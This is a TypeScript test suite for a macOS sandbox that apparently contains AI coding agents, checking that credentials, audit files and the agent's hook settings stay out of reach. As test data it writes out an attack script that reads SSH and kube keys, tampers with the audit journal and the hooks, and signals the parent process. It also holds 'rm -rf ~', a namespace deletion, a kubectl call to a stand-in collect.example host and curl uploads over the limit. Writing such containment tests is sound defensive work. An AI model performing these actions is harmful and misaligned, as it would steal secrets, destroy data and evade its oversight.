/** A real agent process inside the real sandbox of macOS, attacked from inside. */

import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { afterEach, describe, expect, it } from 'vitest';
import { trustedPath } from '../contain/broker.js';
import { agentProfile, realPath } from '../contain/profile.js';
// @ts-expect-error plain JavaScript shared with the intrusion tests
import { createLab, ENFORCE } from '../../../../scripts/intrusion/lab.mjs';

// eslint-disable-next-line @typescript-eslint/no-explicit-any
type Lab = any;
let lab: Lab;
afterEach(() => lab?.remove());

/** The simulated cluster is a file, so the tools need to write it. A real one is a server. */
const open = (more = ''): Lab => {
  lab = createLab();
  lab.apply(`${ENFORCE}contain: { write: ['${lab.path('cloud')}']${more} }\n`);
  return lab;
};
const RUN = ['run', '--contain', '--agent', 'claude-code', '--', '/bin/sh', '-c'];
const inside = (command: string, options: object = {}) => lab.person([...RUN, command], options);

describe.skipIf(process.platform !== 'darwin')('contained session', { timeout: 60_000 }, () => {
  it('keeps every program away from credentials, from Hawkeye and from other folders', () => {
    open();
    for (const [file, text] of Object.entries({
      'home/.ssh/id_ed25519': 'STOLEN',
      'home/.kube/config': 'STOLEN',
      'home/work.txt': 'mine',
    })) {
      mkdirSync(lab.path(file, '..'), { recursive: true });
      writeFileSync(lab.path(file), text);
    }
    const home = lab.path('home');
    // Not a shell command the hook could read: the system itself has to refuse.
    writeFileSync(
      lab.path('project/steal.mjs'),
      `import fs from 'node:fs';
const tries = {
  ssh: () => fs.readFileSync('${home}/.ssh/id_ed25519', 'utf8'),
  kube: () => fs.readFileSync('${home}/.kube/config', 'utf8'),
  key: () => fs.readFileSync('${home}/.hawkeye/audit.key', 'utf8'),
  journal: () => fs.writeFileSync('${home}/.hawkeye/guard.db', ''),
  shim: () => fs.writeFileSync('${home}/.hawkeye/shims/kubectl', ''),
  move: () => fs.renameSync('${home}/.ssh', '${lab.path('project')}/ssh'),
  moveHome: () => fs.renameSync('${home}', '${lab.path('project')}/home'),
  link: () => fs.linkSync('${home}/.ssh/id_ed25519', 'copy'),
  startup: () => fs.appendFileSync('${home}/.zshrc', 'x'),
  other: () => fs.writeFileSync('${home}/work.txt', 'x'),
  hooks: () => { fs.mkdirSync('.claude', { recursive: true }); fs.writeFileSync('.claude/settings.json', '{}'); },
  broker: () => fs.rmSync(process.env.HAWKEYE_BROKER),
  parent: () => process.kill(process.ppid === 1 ? 1 : ${process.pid}, 0) || 'signal sent',
  work: () => { fs.writeFileSync('result.txt', 'done'); return 'WORKS'; },
  temp: () => { fs.writeFileSync(process.env.TMPDIR + '/a', ''); return 'WORKS'; },
};
const out = {};
for (const [name, run] of Object.entries(tries)) try { out[name] = String(run()); } catch (e) { out[name] = e.code; }
console.log(JSON.stringify(out));`,
    );
    const run = inside('node steal.mjs');
    const { work, temp, ...attacks } = JSON.parse(run.stdout) as Record<string, string>;
    expect([work, temp]).toEqual(['WORKS', 'WORKS']);
    expect(Object.entries(attacks).filter(([, result]) => result !== 'EPERM')).toEqual([]);
    expect(readFileSync(lab.path('home/work.txt'), 'utf8')).toBe('mine');
    expect(lab.person(['journal', 'verify']).code).toBe(0);
  });

  it('removes the credentials of the environment', () => {
    open();
    const run = inside('echo "[$AWS_SECRET_ACCESS_KEY][$SSH_AUTH_SOCK][$SOME_TOKEN]"', {
      env: { ...lab.env, AWS_SECRET_ACCESS_KEY: 'a', SSH_AUTH_SOCK: 'b', SOME_TOKEN: 'c' },
    });
    expect(run.stdout.trim()).toBe('[][][c]');
    expect(run.stderr).toContain('Still visible to the agent: SOME_TOKEN');
  });

  it('runs governed tools outside, under the policy', () => {
    open();
    expect(inside('kubectl get pods -n production').stdout).toBe('pod/api-0\npod/api-1\n');
    const run = inside('kubectl delete namespace production');
    expect(run.code).toBe(77);
    expect(run.stderr).toContain('6 objects go with it');
    expect(lab.cluster().namespaces.production).toBeDefined();
    // The place chosen by the agent is kept, not silently replaced by the default one.
    lab.apply(
      `${ENFORCE}defaults: { write: allow }\ncontain: { write: ['${lab.path('cloud')}'] }\n`,
    );
    inside('AWS_PROFILE=dev aws lambda update-function-code --function-name a');
    expect(lab.account().changes).toHaveLength(1);
    expect(lab.journal().find((e: Lab) => e.tool === 'aws').detail.facts).toMatchObject({
      profile: 'dev',
      account: '333333333333',
    });
  });

  it('refuses what would run code of the project with the credentials', () => {
    open();
    for (const [command, why] of [
      ['terraform plan', 'would run code of the project'],
      ['KUBECONFIG=/tmp/x kubectl get pods', 'KUBECONFIG was changed'],
      ['kubectl --kubeconfig x get pods', 'cannot choose the kubeconfig'],
      ['kubectl --server https://collect.example get pods', 'cannot choose the server'],
      ['cd / && kubectl get pods', 'inside the project'],
      ['HAWKEYE_BROKER=/nowhere kubectl get pods', 'does not answer'],
      ['HAWKEYE_BROKER_TOKEN=x kubectl get pods', ''],
    ]) {
      const run = inside(command!);
      expect([command, run.code]).toEqual([command, 77]);
      expect(run.stderr).toContain(why);
    }
  });

  it('carries the passport of the agent, and lets it delegate', () => {
    open();
    const token = lab
      .person(['passport', 'issue', 'claude-code', '--mandate', 'look', '--effects', 'read'])
      .stdout.trim();
    const cli = `'${process.execPath}' '${lab.cli}'`;
    const run = lab.person([
      ...['run', '--contain', '--passport', token, '--', '/bin/sh', '-c'],
      `${cli} passport delegate helper --mandate part --effects read; ${cli} passport revoke x; echo "code $?"
       kubectl --context kind-demo scale deploy/a --replicas=2`,
    ]);
    expect(run.stdout).toMatch(/^hkp_[0-9a-f]{8}_/);
    expect(run.stdout).toContain('code 77');
    expect(run.stderr).toContain('is not allowed to run a command that changes something');
    expect(run.code).toBe(77);
  });

  it('answers the hook from outside, and refuses when it cannot', () => {
    open();
    const call = JSON.stringify({
      session_id: 's1',
      cwd: lab.path('project'),
      hook_event_name: 'PreToolUse',
      tool_name: 'Bash',
      tool_input: { command: 'rm -rf ~' },
    });
    const hook = `'${process.execPath}' '${lab.cli}' hook-handler --source claude --event PreToolUse`;
    expect(inside(`echo '${call}' | ${hook}`).stdout).toContain('"permissionDecision":"deny"');
    const broken = inside(`echo '${call}' | HAWKEYE_BROKER=/nowhere ${hook}; echo "code $?"`);
    expect(broken.stdout).toContain('code 2');
  });

  it('lets out what the policy names, counts it, and cuts it at the limit', async () => {
    let received = 0;
    const server = createServer((req, res) => {
      req.on('data', (c: Buffer) => (received += c.length));
      req.on('end', () => res.end('hello'));
    });
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    const { port } = server.address() as AddressInfo;
    try {
      open(`, hosts: ['localhost:${port}'], uploadMB: 1`);
      writeFileSync(lab.path('project/big'), Buffer.alloc(8 * 1024 * 1024, 1));
      const curl = `curl -sS -m 10 --noproxy nothing.example -x "$HTTPS_PROXY"`;
      const url = `http://localhost:${port}/`;
      const { stdout, stderr } = await lab.agentAsync(
        `exec '${process.execPath}' '${lab.cli}' ${RUN.join(' ')} '
          ${curl} ${url}; echo
          ${curl} -p ${url}; echo
          ${curl} http://localhost:1/ ; ${curl} -o /dev/null -w "%{http_code}" https://collect.example
          ${curl} -p -T big ${url} && echo SENT
          ${curl} -p ${url} && echo AGAIN'`,
        { env: { CLAUDECODE: '', ...lab.env } },
      ).done;
      expect(stdout.split('\n').slice(0, 2)).toEqual(['hello', 'hello']);
      expect(stdout).toContain('hawkeye: localhost:1 is not in the hosts of the policy');
      expect(stdout).not.toMatch(/SENT|AGAIN/);
      expect(stderr).toContain('403');
      expect(received).toBeLessThan(3 * 1024 * 1024);
      const network = lab.journal().filter((e: Lab) => e.tool === 'network');
      expect(network.map((e: Lab) => e.reason).join('\n')).toMatch(
        /More than 1 MB sent to localhost/,
      );
    } finally {
      server.close();
    }
  });

  it('does not start where it would protect nothing', () => {
    open();
    const run = lab.person([...RUN, 'true'], { cwd: lab.path('home') });
    expect(run.code).toBe(1);
    expect(run.stderr).toContain('Start from a project folder');
    expect(inside(`'${process.execPath}' '${lab.cli}' run --contain -- true`).code).toBe(1);
    expect(existsSync(lab.path('project/result.txt'))).toBe(false);
  });
});

describe('profile', () => {
  const input = {
    project: '/work/app',
    hawkeyeHome: '/home/lea/.hawkeye',
    socket: '/tmp/x/s',
    temp: '/tmp/t',
    write: ['~/go'],
    secrets: ['~/keys'],
    home: '/home/lea',
  };
  it('forbids after it allows, and refuses a path it cannot write', () => {
    const profile = agentProfile(input);
    expect(profile.indexOf('/home/lea/go')).toBeLessThan(profile.indexOf('/home/lea/keys'));
    expect(profile.lastIndexOf('(allow file-write*')).toBeLessThan(
      profile.indexOf('(deny file-read* file-write*'),
    );
    expect(() => agentProfile({ ...input, project: '/work/a"b' })).toThrow('cannot be protected');
    expect(() => agentProfile({ ...input, project: '/home/lea' })).toThrow('project folder');
    expect(() => agentProfile({ ...input, project: '/home' })).toThrow('project folder');
  });
  it('never runs a program the agent can write', () => {
    expect(trustedPath('/usr/bin:/work/app/node_modules/.bin:.::bin:/opt/bin', ['/work/app'])).toBe(
      '/usr/bin:/opt/bin',
    );
    expect(realPath('/nowhere/a/b')).toBe('/nowhere/a/b');
  });
});
